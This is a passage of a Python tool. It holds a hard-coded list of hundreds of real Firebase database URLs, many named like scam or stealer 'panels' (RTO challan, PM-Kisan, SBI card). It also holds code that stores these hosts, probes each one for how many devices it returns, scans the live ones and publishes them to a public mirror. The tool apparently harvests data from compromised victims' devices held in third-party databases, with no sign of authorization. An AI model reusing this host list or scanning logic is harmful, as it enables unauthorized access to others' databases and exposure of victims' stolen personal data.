    "https://hjhhgu-default-rtdb.firebaseio.com",
    "https://hjvbjj-92d42-default-rtdb.firebaseio.com",
    "https://hospital-13no-8augu-default-rtdb.firebaseio.com",
    "https://hospital-18-default-rtdb.firebaseio.com",
    "https://hospital-51no-3oct-default-rtdb.firebaseio.com",
    "https://hospital-6bcf3-default-rtdb.firebaseio.com",
    "https://hospital-new-free-default-rtdb.firebaseio.com",
    "https://hospitalyell-27no-22augu-default-rtdb.firebaseio.com",
    "https://how-much-b8baa-default-rtdb.firebaseio.com",
    "https://hshdhdhd-eb7fc-default-rtdb.firebaseio.com",
    "https://hshshhs-51f68-default-rtdb.firebaseio.com",
    "https://hshsjs-9415c-default-rtdb.firebaseio.com",
    "https://hshsndjd-ff778-default-rtdb.firebaseio.com",
    "https://htgibjiuuh-default-rtdb.firebaseio.com",
    "https://hunter-d9ae3-default-rtdb.firebaseio.com",
    "https://huro6777-default-rtdb.firebaseio.com",
    "https://hush-e1f72-default-rtdb.firebaseio.com",
    "https://i-love-daku-default-rtdb.firebaseio.com",
    "https://ibhaiya-default-rtdb.firebaseio.com",
    "https://ijiotiku-default-rtdb.firebaseio.com",
    "https://ilohsh-default-rtdb.firebaseio.com",
    "https://imherenazzx-default-rtdb.firebaseio.com",
    "https://indarjit-12903-default-rtdb.firebaseio.com",
    "https://iphone-df7fe-default-rtdb.firebaseio.com",
    "https://ipl2025-62676-default-rtdb.firebaseio.com",
    "https://jackie-7a125-default-rtdb.firebaseio.com",
    "https://jadugod-a6762-default-rtdb.firebaseio.com",
    "https://jadv-cfb9b-default-rtdb.firebaseio.com",
    "https://jafa-4384a-default-rtdb.firebaseio.com",
    "https://jaja-a5434-default-rtdb.firebaseio.com",
    "https://jajdghl-default-rtdb.firebaseio.com",
    "https://jamtara-a4fe8-default-rtdb.firebaseio.com",
    "https://jamun2pannel-default-rtdb.firebaseio.com",
    "https://jana-770ea-default-rtdb.firebaseio.com",
    "https://janna-fa413-default-rtdb.firebaseio.com",
    "https://janu-38e3c-default-rtdb.firebaseio.com",
    "https://januggj-808ad-default-rtdb.firebaseio.com",
    "https://jddhh-2d245-default-rtdb.firebaseio.com",
    "https://jdid-50428-default-rtdb.firebaseio.com",
    "https://jffhchfh-e981e-default-rtdb.firebaseio.com",
    "https://jgjffitsitssti-default-rtdb.firebaseio.com",
    "https://jhatukismat-15c83-default-rtdb.firebaseio.com",
    "https://jime-10a55-default-rtdb.firebaseio.com",
    "https://jiten-9407b-default-rtdb.firebaseio.com",
    "https://jjjji-6b3cb-default-rtdb.firebaseio.com",
    "https://jjjjjjjjjj-f7e87-default-rtdb.firebaseio.com",
    "https://jk-admin-5c834-default-rtdb.firebaseio.com",
    "https://jocker-b1ca9-default-rtdb.firebaseio.com",
    "https://joffrey-53f15-default-rtdb.firebaseio.com",
    "https://jonny-2313d-default-rtdb.firebaseio.com",
    "https://joojooprivatelimited-default-rtdb.firebaseio.com",
    "https://jujumihiiii-default-rtdb.firebaseio.com",
    "https://kajsjsnsnjajk-default-rtdb.firebaseio.com",
    "https://kajumyjann-default-rtdb.firebaseio.com",
    "https://kaka-8a1b1-default-rtdb.firebaseio.com",
    "https://kali-4610b-default-rtdb.firebaseio.com",
    "https://kali-of-default-rtdb.firebaseio.com",
    "https://kallu-madarchod-default-rtdb.firebaseio.com",
    "https://kalurussian-50427-default-rtdb.firebaseio.com",
    "https://kapil-2ba9a-default-rtdb.firebaseio.com",
    "https://karu-da-2b8bb-default-rtdb.firebaseio.com",
    "https://karuiiii-default-rtdb.firebaseio.com",
    "https://karuuuu890-e3374-default-rtdb.firebaseio.com",
    "https://kashahi-default-rtdb.firebaseio.com",
    "https://kejsjsj-181b9-default-rtdb.firebaseio.com",
    "https://kelash-6a7c4-default-rtdb.firebaseio.com",
    "https://khanpanel-c31a2-default-rtdb.firebaseio.com",
    "https://kiahor-a6f7f-default-rtdb.firebaseio.com",
    "https://kiran-8f050-default-rtdb.firebaseio.com",
    "https://kishan-60a63-default-rtdb.firebaseio.com",
    "https://kishan-ce08c-default-rtdb.firebaseio.com",
    "https://kiy-a8a88-default-rtdb.firebaseio.com",
    "https://kksd-c0e3b-default-rtdb.firebaseio.com",
    "https://kokpanda-f32a4-default-rtdb.firebaseio.com",
    "https://krish-lattu-default-rtdb.firebaseio.com",
    "https://krishna-2182d-default-rtdb.firebaseio.com",
    "https://ksiisnnjjskk-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://kujajjuktg-default-rtdb.firebaseio.com",
    "https://kula-8903d-default-rtdb.firebaseio.com",
    "https://kumar-4d93e-default-rtdb.firebaseio.com",
    "https://kumar-b9b80-default-rtdb.firebaseio.com",
    "https://kumar-fd9d0-default-rtdb.firebaseio.com",
    "https://kumari-d834c-default-rtdb.firebaseio.com",
    "https://kunal-86274-default-rtdb.firebaseio.com",
    "https://kundan-ka-land-default-rtdb.firebaseio.com",
    "https://kylianmbappe-390bc-default-rtdb.firebaseio.com",
    "https://ladh-cb-default-rtdb.firebaseio.com",
    "https://lalan-7c841-default-rtdb.firebaseio.com",
    "https://lalanlandu-d74f0-default-rtdb.firebaseio.com",
    "https://lali-c74e2-default-rtdb.firebaseio.com",
    "https://laxmi4755-d4c8d-default-rtdb.firebaseio.com",
    "https://liaroplundkitopi-default-rtdb.firebaseio.com",
    "https://lion-42371-default-rtdb.firebaseio.com",
    "https://loan-c086c-default-rtdb.firebaseio.com",
    "https://loard-c495e-default-rtdb.firebaseio.com",
    "https://lodarasun-52af9-default-rtdb.firebaseio.com",
    "https://loki-panel-official-default-rtdb.firebaseio.com",
    "https://lol25-9cc11-default-rtdb.firebaseio.com",
    "https://lol33-93b46-default-rtdb.firebaseio.com",
    "https://lol38-81862-default-rtdb.firebaseio.com",
    "https://lol41-51382-default-rtdb.firebaseio.com",
    "https://lol8-99d94-default-rtdb.firebaseio.com",
    "https://lolipop-76333-default-rtdb.firebaseio.com",
    "https://lorurm-default-rtdb.firebaseio.com",
    "https://losskobola-default-rtdb.firebaseio.com",
    "https://lsbksssnsksl-default-rtdb.firebaseio.com",
    "https://lslahgg-default-rtdb.firebaseio.com",
    "https://lucero-b79d9-default-rtdb.firebaseio.com",
    "https://ludasur-maharaj-dk-default-rtdb.firebaseio.com",
    "https://luffy0u-default-rtdb.firebaseio.com",
    "https://lvtalk3-default-rtdb.firebaseio.com",
    "https://maaytmi-default-rtdb.firebaseio.com",
    "https://mafiyaboy-752c8-default-rtdb.firebaseio.com",
    "https://magan-27abc-default-rtdb.firebaseio.com",
    "https://mahadev-65f2c-default-rtdb.firebaseio.com",
    "https://maharashtra-5adf3-default-rtdb.firebaseio.com",
    "https://maiinhkrrhhhbsdk-default-rtdb.firebaseio.com",
    "https://mamaii-default-rtdb.firebaseio.com",
    "https://manish-dfa37-default-rtdb.firebaseio.com",
    "https://manju-9dd86-default-rtdb.firebaseio.com",
    "https://manw-5a445-default-rtdb.firebaseio.com",
    "https://matrixpannel01-default-rtdb.firebaseio.com",
    "https://matrixpannel09-default-rtdb.firebaseio.com",
    "https://matrixpannel13-default-rtdb.firebaseio.com",
    "https://matrixpannel16-default-rtdb.firebaseio.com",
    "https://matrixpannel18-default-rtdb.firebaseio.com",
    "https://matrixpannel19-default-rtdb.firebaseio.com",
    "https://matrixpannel20-default-rtdb.firebaseio.com",
    "https://matrixpannel22-default-rtdb.firebaseio.com",
    "https://matrixpannel23-default-rtdb.firebaseio.com",
    "https://matrixpannel24-default-rtdb.firebaseio.com",
    "https://matrixpannel25-default-rtdb.firebaseio.com",
    "https://matrixpannel26-default-rtdb.firebaseio.com",
    "https://matrixpannel29-default-rtdb.firebaseio.com",
    "https://matrixpannel30-default-rtdb.firebaseio.com",
    "https://matrixpannel33-default-rtdb.firebaseio.com",
    "https://matrixpannel34-default-rtdb.firebaseio.com",
    "https://matrixpannel36-default-rtdb.firebaseio.com",
    "https://matrixpannel38-default-rtdb.firebaseio.com",
    "https://matrixpannel39-default-rtdb.firebaseio.com",
    "https://matrixpannel41-default-rtdb.firebaseio.com",
    "https://matrixpannel42-default-rtdb.firebaseio.com",
    "https://matrixpannel43-default-rtdb.firebaseio.com",
    "https://matrixpannel44-default-rtdb.firebaseio.com",
    "https://matrixpannel45-default-rtdb.firebaseio.com",
    "https://matrixpannel51-default-rtdb.firebaseio.com",
    "https://matrixpannel52-default-rtdb.firebaseio.com",
    "https://matrixpannel53-default-rtdb.firebaseio.com",
    "https://matrixpannel54-default-rtdb.firebaseio.com",
    "https://matrixpannel56-default-rtdb.firebaseio.com",
    "https://matrixpannel57-default-rtdb.firebaseio.com",
    "https://matrixpannel58-default-rtdb.firebaseio.com",
    "https://matrixpannel59-default-rtdb.firebaseio.com",
    "https://matrixpannel87-default-rtdb.firebaseio.com",
    "https://max-r-a94fb-default-rtdb.firebaseio.com",
    "https://maxjoker98-148a1-default-rtdb.firebaseio.com",
    "https://maxjoker98-c388a-default-rtdb.firebaseio.com",
    "https://maxjoker98-d6292-default-rtdb.firebaseio.com",
    "https://medlinebc-80708-default-rtdb.firebaseio.com",
    "https://mera-panel-ceb0d-default-rtdb.firebaseio.com",
    "https://message-e6479-default-rtdb.firebaseio.com",
    "https://mi-fans-9d2fa-default-rtdb.firebaseio.com",
    "https://mitar-ji-default-rtdb.firebaseio.com",
    "https://mithun-new-91-default-rtdb.firebaseio.com",
    "https://mkd-panl-default-rtdb.firebaseio.com",
    "https://mmkk-6722e-default-rtdb.firebaseio.com",
    "https://mmnishh-15c17-default-rtdb.firebaseio.com",
    "https://mmnm-354b8-default-rtdb.firebaseio.com",
    "https://mod-hack-a3a9a-default-rtdb.firebaseio.com",
    "https://mohan-e0b61-default-rtdb.firebaseio.com",
    "https://mohan-pal-a53c6-default-rtdb.firebaseio.com",
    "https://mohi-568e9-default-rtdb.firebaseio.com",
    "https://mohiwuwhe-default-rtdb.firebaseio.com",
    "https://moneymoney-e169d-default-rtdb.firebaseio.com",
    "https://monu-1824e-default-rtdb.firebaseio.com",
    "https://motojaan-d94c6-default-rtdb.firebaseio.com",
    "https://mpannel73-default-rtdb.firebaseio.com",
    "https://mpari-8c10a-default-rtdb.firebaseio.com",
    "https://mpariwahanrr-default-rtdb.firebaseio.com",
    "https://mpariwan15-default-rtdb.firebaseio.com",
    "https://mpravaham27-dedc2-default-rtdb.firebaseio.com",
    "https://mpravahan018-33d64-default-rtdb.firebaseio.com",
    "https://mr-admin-v8-default-rtdb.firebaseio.com",
    "https://mrterah-default-rtdb.firebaseio.com",
    "https://msnyu-d1f3f-default-rtdb.firebaseio.com",
    "https://munasuklaji-1-default-rtdb.firebaseio.com",
    "https://murga-cd712-default-rtdb.firebaseio.com",
    "https://mutthi-68-default-rtdb.firebaseio.com",
    "https://my-admin-05-default-rtdb.firebaseio.com",
    "https://myadmin-6d68b-default-rtdb.firebaseio.com",
    "https://mylove-8a488-default-rtdb.firebaseio.com",
    "https://myname-cc45a-default-rtdb.firebaseio.com",
    "https://myoldmethod-default-rtdb.firebaseio.com",
    "https://mypahlagmai10mosa-default-rtdb.firebaseio.com",
    "https://mypahlagmaigmai1kam-default-rtdb.firebaseio.com",
    "https://mypanl-8b5d3-default-rtdb.firebaseio.com",
    "https://mypnl01-ush-default-rtdb.firebaseio.com",
    "https://naina-singh-default-rtdb.firebaseio.com",
    "https://nakure-6d9b9-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://nana-a18ac-default-rtdb.firebaseio.com",
    "https://neew-e2436-default-rtdb.firebaseio.com",
    "https://nehs-c128b-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://neon-e4ce8-default-rtdb.firebaseio.com",
    "https://new-panel-3-default-rtdb.firebaseio.com",
    "https://new-panel1-default-rtdb.firebaseio.com",
    "https://new-penal-1562b-default-rtdb.firebaseio.com",
    "https://newdipika-20bc6-default-rtdb.firebaseio.com",
    "https://newfrshhsexy-default-rtdb.firebaseio.com",
    "https://newspaperyesf-default-rtdb.firebaseio.com",
    "https://newwbee-default-rtdb.firebaseio.com",
    "https://niraj-c05fd-default-rtdb.firebaseio.com",
    "https://nirajadmin-default-rtdb.firebaseio.com",
    "https://niran-ba596-default-rtdb.firebaseio.com",
    "https://nitaima-default-rtdb.firebaseio.com",
    "https://nitay-d01-default-rtdb.firebaseio.com",
    "https://nitish-560f1-default-rtdb.firebaseio.com",
    "https://nitish-6ab66-default-rtdb.firebaseio.com",
    "https://nitu-5d29d-default-rtdb.firebaseio.com",
    "https://nnnnnn-fab6a-default-rtdb.firebaseio.com",
    "https://no-chori-default-rtdb.firebaseio.com",
    "https://no-time-pass-5fbc1-default-rtdb.firebaseio.com",
    "https://nodhia-default-rtdb.firebaseio.com",
    "https://nsnndk-default-rtdb.firebaseio.com",
    "https://nuladmin-kelu-default-rtdb.firebaseio.com",
    "https://null1-689a6-default-rtdb.firebaseio.com",
    "https://nyawala-3e7c3-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://oct-2733d-default-rtdb.firebaseio.com",
    "https://of-of-9c2e1-default-rtdb.firebaseio.com",
    "https://ohfhf-a951c-default-rtdb.firebaseio.com",
    "https://padding-f392e-default-rtdb.firebaseio.com",
    "https://pagal-fb6cd-default-rtdb.firebaseio.com",
    "https://pakajhchd-default-rtdb.firebaseio.com",
    "https://pande-new-8b89a-default-rtdb.firebaseio.com",
    "https://panel-6988b-default-rtdb.firebaseio.com",
    "https://panel-8029e-default-rtdb.firebaseio.com",
    "https://panelforss-default-rtdb.europe-west1.firebasedatabase.app",
    "https://panelwalakhe-default-rtdb.firebaseio.com",
    "https://pani-1da70-default-rtdb.firebaseio.com",
    "https://pankaj-b-default-rtdb.firebaseio.com",
    "https://papa-ji-6b42b-default-rtdb.firebaseio.com",
    "https://parivahan-x1-default-rtdb.firebaseio.com",
    "https://parvaer-89e4f-default-rtdb.firebaseio.com",
    "https://pawan-5b027-default-rtdb.firebaseio.com",
    "https://pawan-bfa67-default-rtdb.firebaseio.com",
    "https://pawanc-7dbf5-default-rtdb.firebaseio.com",
    "https://payloadmilgay-default-rtdb.firebaseio.com",
    "https://penal-a93a8-default-rtdb.firebaseio.com",
    "https://penal-waw-default-rtdb.firebaseio.com",
    "https://pesalabhi-767d2-default-rtdb.firebaseio.com",
    "https://pikachu-650de-default-rtdb.firebaseio.com",
    "https://pikachu-customer-33-default-rtdb.firebaseio.com",
    "https://pikachu-customer-c7123-default-rtdb.firebaseio.com",
    "https://pilavisallrah3-default-rtdb.firebaseio.com",
    "https://pinku-3-default-rtdb.firebaseio.com",
    "https://pintu-admin-dec7e-default-rtdb.firebaseio.com",
    "https://pjhhsv-ac031-default-rtdb.firebaseio.com",
    "https://pklk-admin-default-rtdb.firebaseio.com",
    "https://planning-with-ai-3dbf6-default-rtdb.firebaseio.com",
    "https://playstore-f5821-default-rtdb.firebaseio.com",
    "https://pm-awash94631-default-rtdb.firebaseio.com",
    "https://pm-kissan-c1568-default-rtdb.firebaseio.com",
    "https://pm-modi-34831-default-rtdb.firebaseio.com",
    "https://pmadmin-19c95-default-rtdb.firebaseio.com",
    "https://pmch-34970-default-rtdb.firebaseio.com",
    "https://pmyojana-7621e-default-rtdb.firebaseio.com",
    "https://pnelpriha-default-rtdb.firebaseio.com",
    "https://pnkjgds-default-rtdb.firebaseio.com",
    "https://pohnaji-2e29d-default-rtdb.firebaseio.com",
    "https://pohnaji-6bfc2-default-rtdb.firebaseio.com",
    "https://pooja-810ce-default-rtdb.firebaseio.com",
    "https://pooja-rto-challain-panel-default-rtdb.firebaseio.com",
    "https://poorbitch07-default-rtdb.firebaseio.com",
    "https://potra-86b85-default-rtdb.firebaseio.com",
    "https://ppprooooo-63d79-default-rtdb.firebaseio.com",
    "https://pramod-panel-cleint-default-rtdb.firebaseio.com",
    "https://prap-e92b3-default-rtdb.firebaseio.com",
    "https://prem-61268-default-rtdb.firebaseio.com",
    "https://prem-962dc-default-rtdb.firebaseio.com",
    "https://premium-12-default-rtdb.firebaseio.com",
    "https://prince-admin-40666-default-rtdb.firebaseio.com",
    "https://princem-abc42-default-rtdb.firebaseio.com",
    "https://priti-a774d-default-rtdb.firebaseio.com",
    "https://proadmin-d029c-default-rtdb.firebaseio.com",
    "https://proffercelawte-default-rtdb.firebaseio.com",
    "https://project-x-50ab7-default-rtdb.firebaseio.com",
    "https://puja-91a48-default-rtdb.firebaseio.com",
    "https://puja-b2ff2-default-rtdb.firebaseio.com",
    "https://puja37-default-rtdb.firebaseio.com",
    "https://puja57-default-rtdb.firebaseio.com",
    "https://pushpa-raj-60ec2-default-rtdb.firebaseio.com",
    "https://radha-7b054-default-rtdb.firebaseio.com",
    "https://rahul-5c37e-default-rtdb.firebaseio.com",
    "https://rahul-709eb-default-rtdb.firebaseio.com",
    "https://rahul-af080-default-rtdb.firebaseio.com",
    "https://rahul-dd40a-default-rtdb.firebaseio.com",
    "https://rahul-e183d-default-rtdb.firebaseio.com",
    "https://rahul-ef8e4-default-rtdb.firebaseio.com",
    "https://rahul246-default-rtdb.firebaseio.com",
    "https://rahul980rahul-default-rtdb.firebaseio.com",
    "https://rahulji-b518c-default-rtdb.firebaseio.com",
    "https://rahult-6230c-default-rtdb.firebaseio.com",
    "https://raj-admin-a4405-default-rtdb.firebaseio.com",
    "https://raj-admin-raj-default-rtdb.firebaseio.com",
    "https://raja-c-2-default-rtdb.firebaseio.com",
    "https://rajeshkumar-5bceb-default-rtdb.firebaseio.com",
    "https://rajkot-c9412-default-rtdb.firebaseio.com",
    "https://rajo-ecc1c-default-rtdb.firebaseio.com",
    "https://rajrutt7-29288-default-rtdb.firebaseio.com",
    "https://raju-b3e2b-default-rtdb.firebaseio.com",
    "https://rajucny-default-rtdb.firebaseio.com",
    "https://rajukumarss-default-rtdb.firebaseio.com",
    "https://rajxgvxb-default-rtdb.firebaseio.com",
    "https://rakesh-3a59d-default-rtdb.firebaseio.com",
    "https://rakesh-e186b-default-rtdb.firebaseio.com",
    "https://rakesh-f0979-default-rtdb.firebaseio.com",
    "https://ramesh-52dc8-default-rtdb.firebaseio.com",
    "https://ramesh-69bcd-default-rtdb.firebaseio.com",
    "https://ramj-2fccd-default-rtdb.firebaseio.com",
    "https://ramu-5dc73-default-rtdb.firebaseio.com",
    "https://ramu-admin-panel-default-rtdb.firebaseio.com",
    "https://randiwala-6258c-default-rtdb.firebaseio.com",
    "https://ravan-id-default-rtdb.firebaseio.com",
    "https://rbl-bank-18675-default-rtdb.firebaseio.com",
    "https://rita-57e43-default-rtdb.firebaseio.com",
    "https://rk-panell-default-rtdb.firebaseio.com",
    "https://ro99910-53b1f-default-rtdb.firebaseio.com",
    "https://rohan-149-default-rtdb.firebaseio.com",
    "https://rohan-3-default-rtdb.firebaseio.com",
    "https://rohit-29789-default-rtdb.firebaseio.com",
    "https://rohitg-67b50-default-rtdb.firebaseio.com",
    "https://room-hotel-default-rtdb.firebaseio.com",
    "https://rto-34-1f836-default-rtdb.firebaseio.com",
    "https://rto-gt6-02-05-2026-default-rtdb.firebaseio.com",
    "https://rto23-a5d99-default-rtdb.firebaseio.com",
    "https://rto43-32636-default-rtdb.firebaseio.com",
    "https://rtx-c9-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://ruparanee21-5b190-default-rtdb.firebasedatabase.app",
    "https://ruparanee21-5b190-default-rtdb.firebaseio.com",
    "https://rupesh-123-default-rtdb.firebaseio.com",
    "https://rupesh-6c5e5-default-rtdb.firebaseio.com",
    "https://rupeshmeharakumardas-default-rtdb.firebaseio.com",
    "https://safi-b575f-default-rtdb.firebaseio.com",
    "https://sala-v1-410b3-default-rtdb.firebaseio.com",
    "https://sallu-9934f-default-rtdb.firebaseio.com",
    "https://saluu-dcb00-default-rtdb.firebaseio.com",
    "https://sandeep-7c405-default-rtdb.firebaseio.com",
    "https://sanj-683c4-default-rtdb.firebaseio.com",
    "https://sanj-cf177-default-rtdb.firebaseio.com",
    "https://sanjay-bhai-34-default-rtdb.firebaseio.com",
    "https://sanjay-y-default-rtdb.firebaseio.com",
    "https://sanju-93bb8-default-rtdb.firebaseio.com",
    "https://sannn-5d617-default-rtdb.firebaseio.com",
    "https://sarkari-kaam-9bdd4-default-rtdb.firebaseio.com",
    "https://sarkarimoneypenal-default-rtdb.firebaseio.com",
    "https://sarwan-67f5c-default-rtdb.europe-west1.firebasedatabase.app",
    "https://satanoopfirebase-47068-default-rtdb.firebaseio.com",
    "https://satish-9d791-default-rtdb.firebaseio.com",
    "https://sbi-card-c24ef-default-rtdb.firebaseio.com",
    "https://sbi6cardfix-default-rtdb.firebaseio.com",
    "https://second-wife-5-default-rtdb.firebaseio.com",
    "https://sexji-ac782-default-rtdb.firebaseio.com",
    "https://sexy-chat-for-me-default-rtdb.firebaseio.com",
    "https://sexychat-cc66f-default-rtdb.firebaseio.com",
    "https://shadowhub-5887c-default-rtdb.firebaseio.com",
    "https://sher-61c70-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://shiva-23bba-default-rtdb.firebaseio.com",
    "https://shiva-7309a-default-rtdb.firebaseio.com",
    "https://shjsjsh-f7ce0-default-rtdb.firebaseio.com",
    "https://shopping-mall-353a6-default-rtdb.firebaseio.com",
    "https://shsh-fb9c8-default-rtdb.firebaseio.com",
    "https://shubh-befd9-default-rtdb.firebaseio.com",
    "https://shy-and-default-rtdb.firebaseio.com",
    "https://sk-admin-bk-v2-default-rtdb.firebaseio.com",
    "https://sk-admin-v12-default-rtdb.firebaseio.com",
    "https://sk-admin-v16-default-rtdb.firebaseio.com",
    "https://sk-admin-v19-default-rtdb.firebaseio.com",
    "https://sk-admin-v3-default-rtdb.firebaseio.com",
    "https://sk-admin-v6-default-rtdb.firebaseio.com",
    "https://sk-devloper-121-default-rtdb.firebaseio.com",
    "https://skraj-2fb05-default-rtdb.firebaseio.com",
    "https://smayraina-e0a12-default-rtdb.firebaseio.com",
    "https://snnnjz-99440-default-rtdb.firebaseio.com",
    "https://sonam-872e5-default-rtdb.firebaseio.com",
    "https://sonam-997e8-default-rtdb.firebaseio.com",
    "https://sonickapapaandhaka-default-rtdb.firebaseio.com",
    "https://sonpari-cac4b-default-rtdb.firebaseio.com",
    "https://sonu-new-c12c5-default-rtdb.firebaseio.com",
    "https://src-rto-chalan-9fc38-default-rtdb.firebaseio.com",
    "https://startuser-fe3d1-default-rtdb.firebaseio.com",
    "https://subhunew-ac0dc-default-rtdb.firebaseio.com",
    "https://subjuoeh-default-rtdb.firebaseio.com",
    "https://sumansk-f1c04-default-rtdb.firebaseio.com",
    "https://sumittt-ad8de-default-rtdb.firebaseio.com",
    "https://sumo-16cc6-default-rtdb.firebaseio.com",
    "https://sundhaiii-default-rtdb.firebaseio.com",
    "https://sunil-3328e-default-rtdb.firebaseio.com",
    "https://sunil-da-default-rtdb.firebaseio.com",
    "https://sunitakumaildidi-default-rtdb.firebaseio.com",
    "https://super-admin-240f4-default-rtdb.firebaseio.com",
    "https://super-income-d7382-default-rtdb.firebaseio.com",
    "https://superman-a0fd7-default-rtdb.firebaseio.com",
    "https://suraj-525d6-default-rtdb.firebaseio.com",
    "https://suraj-54f63-default-rtdb.firebaseio.com",
    "https://suraj1932-468ad-default-rtdb.firebaseio.com",
    "https://suresh-7ec38-default-rtdb.firebaseio.com",
    "https://t-studi-default-rtdb.firebaseio.com",
    "https://taaaar-f97b6-default-rtdb.firebaseio.com",
    "https://tabuna-4e962-default-rtdb.firebaseio.com",
    "https://taetan-d810f-default-rtdb.firebaseio.com",
    "https://taniya-setup-panel-default-rtdb.firebaseio.com",
    "https://taposh-194ca-default-rtdb.firebaseio.com",
    "https://teddymcdonald-81002-default-rtdb.firebaseio.com",
    "https://tekoff-7a789-default-rtdb.firebaseio.com",
    "https://terimaakichut-ce92d-default-rtdb.firebaseio.com",
    "https://test-9d3d9-default-rtdb.firebaseio.com",
    "https://tested-d85ca-default-rtdb.firebaseio.com",
    "https://testingyou-2dcac-default-rtdb.firebaseio.com",
    "https://tiger-677a7-default-rtdb.firebaseio.com",
    "https://tinku-152d3-default-rtdb.firebaseio.com",
    "https://tino53-default-rtdb.firebaseio.com",
    "https://titanicboy18-21046-default-rtdb.firebaseio.com",
    "https://toni-panel-default-rtdb.firebaseio.com",
    "https://toniya-b3a9c-default-rtdb.firebaseio.com",
    "https://trhhtjhtdf-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://tryagain2new-default-rtdb.firebaseio.com",
    "https://twoo-2c7e8-default-rtdb.firebaseio.com",
    "https://txf6g7g7guguvy-default-rtdb.firebaseio.com",
    "https://udihd-540b4-default-rtdb.firebaseio.com",
    "https://udit-fee74-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://ujjpmkisan-default-rtdb.firebaseio.com",
    "https://uk-addmin-default-rtdb.firebaseio.com",
    "https://unknown-5b51e-default-rtdb.firebaseio.com",
    "https://updy-2b5ab-default-rtdb.firebaseio.com",
    "https://uuuu-3efec-default-rtdb.firebaseio.com",
    "https://uuuu-c9515-default-rtdb.firebaseio.com",
    "https://vampvm-46620-default-rtdb.firebaseio.com",
    "https://vampvm-9a0c5-default-rtdb.firebaseio.com",
    "https://vault-29e76-default-rtdb.firebaseio.com",
    "https://vhjhfhjgjy-default-rtdb.firebaseio.com",
    "https://videocalls-f3434-default-rtdb.firebaseio.com",
    "https://vijay-4-default-rtdb.firebaseio.com",
    "https://vijay1-39156-default-rtdb.firebaseio.com",
    "https://vikram-299fc-default-rtdb.firebaseio.com",
    "https://viralvideo-646fc-default-rtdb.firebaseio.com",
    "https://virat-58ba8-default-rtdb.firebaseio.com",
    "https://virat1-a6e81-default-rtdb.firebaseio.com",
    "https://vishnu-cha-1-default-rtdb.firebaseio.com",
    "https://vishres-cartoon-default-rtdb.firebaseio.com",
    "https://vivov-df9bb-default-rtdb.firebaseio.com",
    "https://vsksjopjk-default-rtdb.firebaseio.com",
    "https://webfund3-default-rtdb.firebaseio.com",
    "https://westsidestory-1334f-default-rtdb.firebaseio.com",
    "https://whyalays-default-rtdb.firebaseio.com",
    "https://xnxjjx-9657e-default-rtdb.firebaseio.com",
    "https://xxxxz-2e129-default-rtdb.firebaseio.com",
    "https://ybvggg-aa0f5-default-rtdb.firebaseio.com",
    "https://yellow-new-panel-default-rtdb.firebaseio.com",
    "https://yellow-new-panel-rto-srrbdb-default-rtdb.firebaseio.com",
    "https://yellowstone-7a62e-default-rtdb.firebaseio.com",
    "https://your-father-81327-default-rtdb.firebaseio.com",
    "https://yoyo22222-default-rtdb.firebaseio.com",
    "https://yt-khan-default-rtdb.firebaseio.com",
    "https://yuttdftt-default-rtdb.firebaseio.com",
    "https://zalazala-854c5-default-rtdb.firebaseio.com",
    "https://zindagi-f8a52-default-rtdb.firebaseio.com",
]


def normalize_node(url: str) -> str:
    """Any firebase-ish url -> canonical https root without trailing slash."""
    u = (url or "").strip().strip('",\'')
    if not u:
        return ""
    if not u.startswith("http"):
        if "." in u and "/" not in u.split(".")[0]:
            u = "https://" + u
        else:
            return ""
    u = u.split("?")[0].split("#")[0]
    u = u.rstrip("/")
    u = re.sub(r"\.json$", "", u, flags=re.I)
    if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
        return ""
    return u


def node_id(url: str) -> str:
    return hashlib.sha1(url.encode()).hexdigest()[:10]


def node_label(url: str) -> str:
    host = re.sub(r"^https?://", "", url).split("/")[0]
    return host.split(".")[0][:22]


def _builtin_seed() -> list[str]:
    """Panels shipped inside the package (harvested from the owner's channel)."""
    out: list[str] = []
    try:
        with open(BUILTIN_FILE, encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                u = normalize_node(line.strip())
                if u:
                    out.append(u)
    except Exception:                               # noqa: BLE001
        pass
    return list(dict.fromkeys(out))


def load_nodes() -> list[str]:
    with _lock:
        data = _read_json(NODES_FILE, None)
        if not isinstance(data, list) or not data:
            data = [normalize_node(u) for u in BUILTIN_NODES]
            data += _builtin_seed()
            data = [u for u in dict.fromkeys(data) if u]
            _write_json(NODES_FILE, data)
        return [u for u in data if u]


def save_nodes(nodes: list[str]) -> None:
    with _lock:
        _write_json(NODES_FILE, list(dict.fromkeys(nodes)))
    # push the new list to the public mirror so the static Mini App sees it
    # immediately (it polls that mirror every ~20s)
    try:
        mirror_publish_nodes(force=True)
    except Exception:                               # noqa: BLE001
        pass


#  node list mutations are read-modify-write; keep them serialised without
#  holding the global storage lock across the mirror publish
_nodes_lock = threading.RLock()


def add_nodes(urls: list[str]) -> tuple[int, int]:
    with _nodes_lock:
        have = load_nodes()
        seen = set(have)
        added = 0
        for raw in urls:
            u = normalize_node(raw)
            if u and u not in seen and len(have) < MAX_NODES:
                have.append(u)
                seen.add(u)
                added += 1
        if added:
            save_nodes(have)
        return added, len(have)


def remove_node(url: str) -> bool:
    with _nodes_lock:
        nodes = load_nodes()
        u = normalize_node(url)
        if u in nodes:
            nodes.remove(u)
            save_nodes(nodes)
            return True
        return False


# ---- node health -------------------------------------------------------------
#  A 20k-panel directory is only useful if the Mini App is not forced to scan
#  dead hosts.  A background prober keeps a per-panel health record (how many
#  devices the panel returned last time), the scanner works on live panels
#  only, and the Mini App is published just the panels that actually answer.
_health: dict = {}
MAX_SCAN_NODES = int(os.environ.get("MAX_SCAN_NODES", "600"))
VERIFY_CONCURRENCY = int(os.environ.get("VERIFY_CONCURRENCY", "16"))
VERIFY_TTL = int(os.environ.get("VERIFY_TTL", str(6 * 3600)))


def load_health() -> dict:
    global _health
    if _health:
        return _health
    data = _read_json(HEALTH_FILE, {})
    _health = data if isinstance(data, dict) else {}
    return _health


def save_health() -> None:
    with _lock:
        _write_json(HEALTH_FILE, _health)


def health_of(url: str) -> dict:
    return load_health().get(normalize_node(url)) or {}


def live_nodes(limit: int = 0) -> list[str]:
